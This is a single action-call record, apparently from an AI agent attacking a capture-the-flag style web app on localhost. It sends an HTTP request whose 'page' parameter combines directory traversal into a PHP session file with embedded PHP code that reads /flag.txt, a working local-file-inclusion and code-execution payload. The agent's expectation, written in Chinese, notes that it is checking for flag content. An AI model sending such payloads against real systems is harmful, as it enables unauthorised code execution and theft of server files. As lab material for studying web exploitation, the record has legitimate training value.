# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含flag内容或PHP代码执行结果","directly_call_identifier":"lfi_include_sess_cookie_polluted","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"GET","query-params":"page=../../../../../../tmp/sess_\u003c?php echo file_get_contents('/flag.txt'); ?\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"next_movements":[{"id":"session_file_inclusion","op":"done"}]}
```

